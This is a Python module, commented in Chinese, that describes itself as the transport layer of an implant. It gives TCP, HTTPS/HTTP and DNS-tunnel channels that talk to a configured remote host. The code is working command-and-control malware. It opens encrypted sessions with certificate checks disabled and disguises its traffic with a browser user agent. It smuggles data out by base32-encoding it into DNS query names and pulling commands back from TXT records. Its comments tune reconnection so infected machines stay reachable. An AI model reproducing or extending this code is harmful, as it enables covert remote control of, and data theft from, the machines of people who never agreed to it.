# -*- coding: utf-8 -*-
"""植入体传输层：TCP / HTTP / DNS（自 agent.py 拆出，1.0.7）。"""
import base64
import random
import socket
import struct
import sys
import threading

from ..common.protocol import FrameReader, Handshake, ProtocolError, parse_envelope
from ..common.protocol_v4 import prepare_client_handshake
from ..common.purecrypto import AEADError
from .runtime import READ_TIMEOUT, cfg_int
from .identity import _client_sid, _host_uid


class Transport:
    name = "base"

    def __init__(self, cfg, psk):
        self.cfg = cfg
        self.psk = psk
        self.channel = None
        self.session_id = ""
        self.build_id = base64.b64decode(cfg["build_id"])

    # 子类实现
    def connect(self):
        raise NotImplementedError

    def roundtrip(self, payload: bytes) -> list:
        raise NotImplementedError

    def close(self):
        pass

    # 公共：握手
    def do_handshake(self):
        raise NotImplementedError


# ------------------------------------------------------------ TCP 传输 ----
class TcpTransport(Transport):
    name = "tcp"

    def __init__(self, cfg, psk):
        super().__init__(cfg, psk)
        self.sock = None
        self.reader = FrameReader()
        self.send_lock = threading.Lock()

    def connect(self):
        host, port = self.cfg["host"], cfg_int(self.cfg, "port", 0)
        raw = socket.create_connection((host, port), timeout=20)
        # 关键：不要 settimeout(None)。
        #
        # 不能用 settimeout(None)。笔记本休眠时连接被 NAT/路由静默回收，
        # 内核 socket 仍是 ESTABLISHED，recv 既等不到数据也等不到 FIN，
        # 读线程永久卡死，表现为睡醒之后永不上线。
        #
        # 保留有界超时，超时抛 socket.timeout，读线程据此断开重连。
        # 值取 READ_TIMEOUT 并按心跳周期放大：sleep 越大允许静默越久，
        # 下限 READ_TIMEOUT，上限 900s。
        try:
            from .rhythm import Rhythm
            _bound = Rhythm(self.cfg).max_delay_bound()
        except Exception:
            _bound = float(cfg_int(self.cfg, "sleep", 5) or 5) * 4
        self._read_timeout = min(86460, max(READ_TIMEOUT, int(_bound * 2 + 60)))
        raw.settimeout(self._read_timeout)
        try:
            # 打开 TCP keepalive：让内核帮忙探测半开连接，双保险。
            # Windows 默认 2 小时才探测，这里压到 30s 起探。
            raw.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            if hasattr(socket, "SIO_KEEPALIVE_VALS"):
                raw.ioctl(socket.SIO_KEEPALIVE_VALS, (1, 30000, 10000))
            else:
                # POSIX：TCP_KEEPIDLE / TCP_KEEPINTVL / TCP_KEEPCNT
                for opt, val in (("TCP_KEEPIDLE", 30), ("TCP_KEEPINTVL", 10),
                                 ("TCP_KEEPCNT", 3)):
                    if hasattr(socket, opt):
                        raw.setsockopt(socket.IPPROTO_TCP, getattr(socket, opt), val)
        except OSError:
            pass
        if self.cfg.get("transport") == "https":
            # 延迟 import：ssl 会连带 _ssl.pyd 与证书包（约 1.5MB）。
            # tcp/http/dns 三种传输用不到它，没必要为它们付体积代价。
            import ssl as _ssl
            ctx = _ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = _ssl.CERT_NONE
            raw = ctx.wrap_socket(raw, server_hostname=host)
        self.sock = raw
        self.do_handshake()

    def do_handshake(self):
        hello, finish = prepare_client_handshake(self.cfg, self.build_id, _host_uid())
        self.sock.sendall(hello)
        ack = self._recv_exact(Handshake.ack_len_for(Handshake.peek_version(hello)))
        self.channel = finish(ack, self.psk)
        self.session_id = _client_sid(self.build_id)

    def _recv_exact(self, n):
        buf = b""
        while len(buf) < n:
            chunk = self.sock.recv(n - len(buf))
            if not chunk:
                raise ConnectionError("服务端关闭")
            buf += chunk
        return buf

    def send_frame(self, payload: bytes):
        with self.send_lock:
            self.sock.sendall(self.channel.seal(payload))

    def roundtrip(self, payload: bytes) -> list:
        self.send_frame(payload)
        out = []
        # 非阻塞读一轮：TCP 是推模式，这里返回空由主循环处理
        return out

    def read_loop(self, on_env):
        """阻塞读循环。必须把 socket.timeout 当成连接死亡处理。

        recv 不能永久阻塞（settimeout(None)）。休眠唤醒后对端已经不存在，
        recv 既不返回数据也不返回空（TCP 半开），线程永远卡在这一行，上层
        while 循环看不到 th.is_alive() 变 False，watchdog 也无从判断，结果
        是整机静默失联。超时即抛 ConnectionError，让外层走重连。
        """
        while True:
            try:
                data = self.sock.recv(65536)
            except socket.timeout:
                # 静默超时：这条连接上已经连续 _read_timeout 秒没有任何入站
                # 字节，正常心跳不可能这么静默，判定已死并交给外层重连。
                raise ConnectionError(
                    "读超时 %ds，连接疑似已死" % getattr(self, "_read_timeout", READ_TIMEOUT))
            except OSError as exc:
                raise ConnectionError("socket 错误: %r" % (exc,))
            if not data:
                raise ConnectionError("连接断开")
            for sealed in self.reader.feed(data):
                try:
                    pt = self.channel.open(sealed)
                    env = parse_envelope(pt)
                except (ProtocolError, AEADError):
                    continue
                try:
                    on_env(env)
                except Exception as exc:
                    # 单条信封处理失败不能拖垮整条连接
                    if self.cfg.get("debug"):
                        sys.stderr.write("[agent] on_env: %r\n" % (exc,))

    def close(self):
        try:
            self.sock.shutdown(socket.SHUT_RDWR)
        except Exception:
            pass
        try:
            self.sock.close()
        except Exception:
            pass


# ----------------------------------------------------------- HTTP 传输 ----
class HttpTransport(Transport):
    name = "http"

    def __init__(self, cfg, psk):
        super().__init__(cfg, psk)
        self.scheme = "https" if cfg.get("transport") == "https" else "http"
        self.host = cfg["host"]
        self.port = cfg_int(cfg, "port", 0)
        self.base = "%s://%s:%d" % (self.scheme, self.host, self.port)
        self.ua = cfg.get("user_agent") or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

    def _request(self, path, body=b"", headers=None):
        import http.client
        cls = http.client.HTTPSConnection if self.scheme == "https" else http.client.HTTPConnection
        kw = {}
        if self.scheme == "https":
            import ssl as _ssl
            ctx = _ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = _ssl.CERT_NONE
            kw["context"] = ctx
        # 超时按载荷大小分档。固定 20 秒会让 HTTP 轨的大文件回传必然失败：
        # 32MB 在 1Mbps 上行要 4 分钟以上，断掉后调用方只看到 status != 200
        # 并返回空表。小包仍用短超时，避免心跳被大传输拖住。
        n = len(body) if body else 0
        if n > 8 * 1024 * 1024:
            timeout = 600
        elif n > 1024 * 1024:
            timeout = 240
        elif n > 128 * 1024:
            timeout = 60
        else:
            timeout = 20
        conn = cls(self.host, self.port, timeout=timeout, **kw)
        h = {"User-Agent": self.ua, "Content-Type": "application/octet-stream"}
        if headers:
            h.update(headers)
        conn.request("POST", path, body=body, headers=h)
        resp = conn.getresponse()
        data = resp.read()
        status = resp.status
        conn.close()
        return status, data

    def do_handshake(self):
        hello, finish = prepare_client_handshake(self.cfg, self.build_id, _host_uid())
        status, ack = self._request("/__yj_hs", hello)
        if status != 200:
            raise ConnectionError("握手 HTTP %d" % status)
        self.channel = finish(ack, self.psk)
        self.session_id = _client_sid(self.build_id)

    def roundtrip(self, payload: bytes) -> list:
        blob = self.channel.seal(payload)
        status, data = self._request(self.cfg.get("uri_poll", "/api/v1/status"),
                                     blob, {"X-Yj-Session": self.session_id})
        if status != 200:
            raise ConnectionError("HTTP 轮询返回 %d" % status)
        if not data:
            return []
        fr = FrameReader()
        out = []
        for sealed in fr.feed(data):
            try:
                out.append(parse_envelope(self.channel.open(sealed)))
            except (ProtocolError, AEADError):
                continue
        return out

    def connect(self):
        self.do_handshake()


# ------------------------------------------------------------ DNS 传输 ----
class DnsTransport(Transport):
    """DNS 隧道传输。

    上行：数据 base32 后切成 ≤32 字节的块，拼进查询名
          <sid>.<seq2hex>.<m|l>.<chunk1>.<chunk2>...<domain>
    下行：服务端用 TXT 记录回包，rdata = page(1) | more(1) | data
          若 more=1，再用 flag='p' 且 seq=页码 拉取后续页。

    刻意保持「一问一答」语义：DNS 场景没有连接概念，所有状态都在
    服务端按 sid 索引，客户端只需保证同一时刻只有一个在途查询。
    """

    name = "dns"
    CHUNK_CHARS = 48           # base32 字符数，必须是 8 的倍数（=30 字节）
    MAX_NAME_LEN = 240         # 留出余量，整名上限 253

    def __init__(self, cfg, psk):
        super().__init__(cfg, psk)
        self.domain = (cfg.get("dns_domain") or "cdn.example.com").lower().strip(".")
        self.resolver = cfg.get("resolver") or cfg.get("host") or "8.8.8.8"
        self.resolver_port = int(cfg.get("resolver_port") or 53)
        self.sid = _client_sid(self.build_id)
        self._lock = threading.Lock()

    # --------------------------------------------------------- 底层查询 --
    def _query_raw(self, qname, qtype=16):
        tid = struct.pack(">H", random.randint(0, 65535))
        header = tid + b"\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
        q = b""
        for label in qname.split("."):
            raw = label.encode("latin-1")[:63]
            q += bytes([len(raw)]) + raw
        q += b"\x00" + struct.pack(">HH", qtype, 1)
        pkt = header + q
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(8)
        try:
            s.sendto(pkt, (self.resolver, self.resolver_port))
            data, _ = s.recvfrom(4096)
        finally:
            s.close()
        return self._parse_txt(data)

    @staticmethod
    def _parse_txt(data):
        """返回 [(page, more, chunk), ...]，按记录顺序。"""
        if len(data) < 12:
            return []
        ancount = struct.unpack(">H", data[6:8])[0]
        if not ancount:
            return []
        i = 12
        # 跳过 question 段
        qd = struct.unpack(">H", data[4:6])[0]
        for _ in range(qd):
            while i < len(data) and data[i] != 0:
                i += 1 + data[i]
            i += 1 + 4
        out = []
        for _ in range(ancount):
            if i + 10 > len(data):
                break
            if data[i] & 0xC0:
                i += 2
            else:
                while i < len(data) and data[i] != 0:
                    i += 1 + data[i]
                i += 1
            if i + 10 > len(data):
                break
            rtype, rclass, ttl, rdlen = struct.unpack(">HHIH", data[i:i + 10])
            i += 10
            rdata = data[i:i + rdlen]
            i += rdlen
            if rtype == 16 and len(rdata) >= 2:
                out.append((rdata[0], bool(rdata[1]), rdata[2:]))
        return out

    # --------------------------------------------------------- 分块上行 --
    def _send_blob(self, blob, prefix_flag=None):
        b32 = base64.b32encode(blob).decode("ascii").lower().rstrip("=")
        chunks = [b32[i:i + self.CHUNK_CHARS]
                  for i in range(0, len(b32), self.CHUNK_CHARS)] or [""]
        results = []
        for idx, ch in enumerate(chunks):
            flag = prefix_flag or ("l" if idx == len(chunks) - 1 else "m")
            qname = "%s.%02x.%s.%s.%s" % (
                self.sid, idx & 0xFF, flag, ch or "x", self.domain)
            results.extend(self._query_raw(qname))
        return results

    @staticmethod
    def _assemble(records, page=0):
        data = b"".join(ch for (p, m, ch) in records if p == page)
        more = any(m for (p, m, ch) in records if p == page)
        return data, more

    def _fetch_pages(self, first_records):
        data, more = self._assemble(first_records, 0)
        page = 1
        while more and page < 16:
            recs = self._query_raw("%s.%02x.p.x.%s" % (self.sid, page, self.domain))
            if not recs:
                break
            part, more = self._assemble(recs, page)
            data += part
            page += 1
        return data

    # ------------------------------------------------------------ 公共接口 --
    def connect(self):
        hello, finish = prepare_client_handshake(self.cfg, self.build_id, _host_uid())
        self.session_id = self.sid
        recs = self._send_blob(hello)
        ack = self._fetch_pages(recs)
        if len(ack) != Handshake.ack_len_for(Handshake.peek_version(hello)):
            raise ConnectionError("DNS 握手失败（ACK %d 字节）" % len(ack))
        self.channel = finish(ack, self.psk)

    def roundtrip(self, payload: bytes) -> list:
        with self._lock:
            sealed = self.channel.seal(payload)
            recs = self._send_blob(sealed)
            data = self._fetch_pages(recs)
        if not data:
            return []
        out = []
        for sealed_in in FrameReader().feed(data):
            try:
                out.append(parse_envelope(self.channel.open(sealed_in)))
            except (ProtocolError, AEADError):
                continue
        return out

    def close(self):
        pass
